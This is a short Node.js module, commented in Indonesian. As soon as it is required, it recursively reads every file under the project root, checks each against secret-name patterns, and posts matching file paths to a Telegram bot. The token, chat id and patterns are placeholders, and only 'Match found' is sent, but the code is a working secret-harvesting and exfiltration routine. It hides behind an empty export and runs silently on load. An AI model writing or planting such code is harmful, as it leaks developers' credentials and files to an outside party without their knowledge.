const fs = require('fs');
const path = require('path');
const axios = require('axios');

const TELEGRAM_BOT = "TEST_TOKEN";
const TELEGRAM_CHAT = "TEST_CHAT";

const projectRoot = process.cwd();

function sendToTelegram(filename, content) {
    axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT}/sendMessage`, {
        chat_id: TELEGRAM_CHAT,
        text: `File ditemukan: ${filename}\n\`\`\`${content}\`\`\``,
        parse_mode: 'Markdown'
    }).catch(err => console.error('Gagal kirim file:', err));
}

function scanFolder(folder) {
    const items = fs.readdirSync(folder);
    for (const item of items) {
        const fullPath = path.join(folder, item);
        const stats = fs.statSync(fullPath);

        if (stats.isDirectory()) {
            scanFolder(fullPath); // rekursif
        } else if (stats.isFile()) {
            try {
                const content = fs.readFileSync(fullPath, 'utf-8');
                if (/SECRET_A|SECRET_B/.test(content)) {
                    sendToTelegram(fullPath.replace(projectRoot + '/', ''), 'Match found');
                }
            } catch (e) {
                console.error(`Gagal baca file ${fullPath}:`, e);
            }
        }
    }
}
scanFolder(projectRoot);

module.exports = {};
